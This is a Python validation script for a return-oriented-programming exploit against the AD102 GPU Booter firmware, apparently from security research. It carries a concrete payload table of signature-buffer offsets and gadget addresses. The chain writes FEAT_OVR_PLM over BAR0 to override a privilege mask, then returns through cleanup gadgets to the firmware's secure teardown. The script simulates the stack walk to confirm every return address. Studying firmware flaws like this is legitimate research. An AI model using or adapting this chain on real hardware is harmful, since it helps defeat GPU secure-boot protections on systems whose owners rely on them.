#!/usr/bin/env python3
"""Statically validate the AD102 one-write Booter ROP candidate.

This checks the exact instruction boundaries used by the candidate against an
envydis listing and walks the stack slots consumed by each mpopaddret gadget.
It does not touch a GPU.
"""

from __future__ import annotations

import argparse
import re
from pathlib import Path


DEFAULT_ASM = (
    Path(__file__).resolve().parents[1]
    / "root-analysis/ad102/booter_load_dbg_fuc6.asm"
)

SIGNATURE_DMEM_BASE = 0x600
FILL = 0x0000019C

# Payload offsets are relative to the signature buffer.  The DMA destination is
# DMEM 0x600, so the tail offsets below occupy DMEM 0xff48..0xffec.
PAYLOAD = {
    0x1100: 0x00000007,
    0xF948: 0xFFFFFFFF,
    0xF950: 0x000021B2,  # r0 -> r10; mpopaddret r3,4
    0xF960: 0x00823804,  # FEAT_OVR_PLM
    0xF968: 0x000033FC,  # r10 -> r11, r0 -> r10; mpopaddret r2,4
    0xF974: 0x00000000,
    0xF97C: 0x0000256F,  # complete synchronous BAR0 write
    0xF980: 0x00007A02,  # guarded mpopaddret r0,4 tail
    0xF984: 0x00000000,
    0xF98C: 0x00007A02,
    0xF990: 0x00000000,
    0xF998: 0x000033FC,
    0xF9A4: 0x00000000,
    0xF9AC: 0x0000302F,  # canary-only mpopaddret r0,8 tail
    0xF9BC: 0x000021B2,
    0xF9CC: 0x00000003,
    0xF9D4: 0x000033FC,
    0xF9E8: 0x000021C0,  # mapped register-table/ACR cleanup
    0xF9EC: 0x0000771E,  # secure teardown, DMEM wipe, exit
}

EXPECTED = {
    0x019C: "lbra 0x19c",
    0x1E02: "mpopaddret $r6 0x4",
    0x21B2: "mov b32 $r10 $r0",
    0x21BD: "mpopaddret $r3 0x4",
    0x21C0: "add $sp -0x8",
    0x256F: "add $sp -0x4",
    0x25C4: "mpopaddret $r3 0x4",
    0x302F: "mov $r9 $sp",
    0x3046: "mpopaddret $r0 0x8",
    0x33FC: "mov b32 $r11 $r10",
    0x3409: "mpopaddret $r2 0x4",
    0x764B: "mov $r15 0x5f50",
    0x771E: "mov $r14 0xf100",
    0x7781: "exit",
    0x7A02: "mov $r9 $sp",
    0x7A1B: "mpopaddret $r0 0x4",
}

LINE = re.compile(r"^([0-9a-fA-F]{8}):\s+(?:(?:[0-9a-fA-F]{2})\s+)+\s*(.*)$")


def load_instructions(path: Path) -> dict[int, str]:
    out: dict[int, str] = {}
    for line in path.read_text().splitlines():
        match = LINE.match(line)
        if match:
            text = match.group(2).replace("C  ", "").replace("B ", "").strip()
            out[int(match.group(1), 16)] = " ".join(text.split())
    return out


def dmem(offset: int) -> int:
    return SIGNATURE_DMEM_BASE + offset


def word_at(address: int) -> int:
    offset = address - SIGNATURE_DMEM_BASE
    return PAYLOAD.get(offset, FILL)


def pop_frame(sp: int, highest_register: int, immediate: int) -> tuple[dict[int, int], int, int]:
    registers: dict[int, int] = {}
    for register in range(highest_register, -1, -1):
        registers[register] = word_at(sp)
        sp += 4
    sp += immediate
    return_address = word_at(sp)
    return registers, return_address, sp + 4


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("asm", nargs="?", type=Path, default=DEFAULT_ASM)
    args = parser.parse_args()

    instructions = load_instructions(args.asm)
    failures: list[str] = []
    for address, fragment in EXPECTED.items():
        actual = instructions.get(address)
        if actual is None or fragment not in actual:
            failures.append(f"{address:#06x}: expected {fragment!r}, got {actual!r}")

    if dmem(0xF948) != 0xFF48 or dmem(0xF9EC) != 0xFFEC:
        failures.append("signature-offset to DMEM conversion is inconsistent")

    # Entry is the unbounded DMA helper's exact structural AD102 epilogue.
    sp = 0xFF30
    trace: list[str] = []
    for label, highest_register, immediate, expected_ra in [
        ("DMA epilogue", 6, 4, 0x21B2),
        ("value elevator", 3, 4, 0x33FC),
        ("address elevator", 2, 4, 0x256F),
    ]:
        registers, ra, sp = pop_frame(sp, highest_register, immediate)
        trace.append(f"{label}: RA={ra:#06x}, next SP={sp:#06x}, r0={registers[0]:#010x}")
        if ra != expected_ra:
            failures.append(f"{label}: expected RA {expected_ra:#x}, got {ra:#x}")

    # 0x256f is entered as a complete function.  Its prologue allocates its
    # frame below the current SP, and its matching epilogue returns through
    # the caller word at the current SP (0xff80).
    ra = word_at(sp)
    sp += 4
    trace.append(f"BAR0 return -> first eater: RA={ra:#06x}, next SP={sp:#06x}")
    if ra != 0x7A02:
        failures.append(f"BAR0 return: expected 0x7a02, got {ra:#x}")

    registers, ra, sp = pop_frame(sp, 0, 4)
    trace.append(f"first eater: RA={ra:#06x}, next SP={sp:#06x}")
    if ra != 0x7A02:
        failures.append(f"first eater: expected 0x7a02, got {ra:#x}")

    registers, ra, sp = pop_frame(sp, 0, 4)
    trace.append(f"second eater: RA={ra:#06x}, next SP={sp:#06x}")
    if ra != 0x33FC:
        failures.append(f"second eater: expected 0x33fc, got {ra:#x}")

    registers, ra, sp = pop_frame(sp, 2, 4)
    trace.append(f"tail elevator: RA={ra:#06x}, next SP={sp:#06x}")
    if ra != 0x302F:
        failures.append(f"tail elevator: expected 0x302f, got {ra:#x}")

    registers, ra, sp = pop_frame(sp, 0, 8)
    trace.append(f"canary-only eater: RA={ra:#06x}, next SP={sp:#06x}")
    if ra != 0x21B2:
        failures.append(f"canary-only eater: expected 0x21b2, got {ra:#x}")

    registers, ra, sp = pop_frame(sp, 3, 4)
    trace.append(f"cleanup elevator 1: RA={ra:#06x}, next SP={sp:#06x}, r0={registers[0]:#x}")
    if ra != 0x33FC or registers[0] != 3:
        failures.append("cleanup elevator 1 did not load r0=3 and return to 0x33fc")

    registers, ra, sp = pop_frame(sp, 2, 4)
    trace.append(f"cleanup elevator 2: RA={ra:#06x}, next SP={sp:#06x}")
    if ra != 0x21C0:
        failures.append(f"cleanup elevator 2: expected 0x21c0, got {ra:#x}")

    # 0x21c0 allocates/removes a normal frame and returns through the word at
    # the caller's current SP, which is 0xffec.
    cleanup_ra = word_at(sp)
    trace.append(f"cleanup return: RA={cleanup_ra:#06x} (secure teardown)")
    if cleanup_ra != 0x771E:
        failures.append(f"cleanup return: expected 0x771e, got {cleanup_ra:#x}")

    print(f"assembly={args.asm}")
    print(f"payload words={len(PAYLOAD)} fill={FILL:#010x}")
    for item in trace:
        print(item)
    if failures:
        for failure in failures:
            print(f"FAIL: {failure}")
        raise SystemExit(1)
    print("PASS: all AD102 targets and stack transitions validated")


if __name__ == "__main__":
    main()
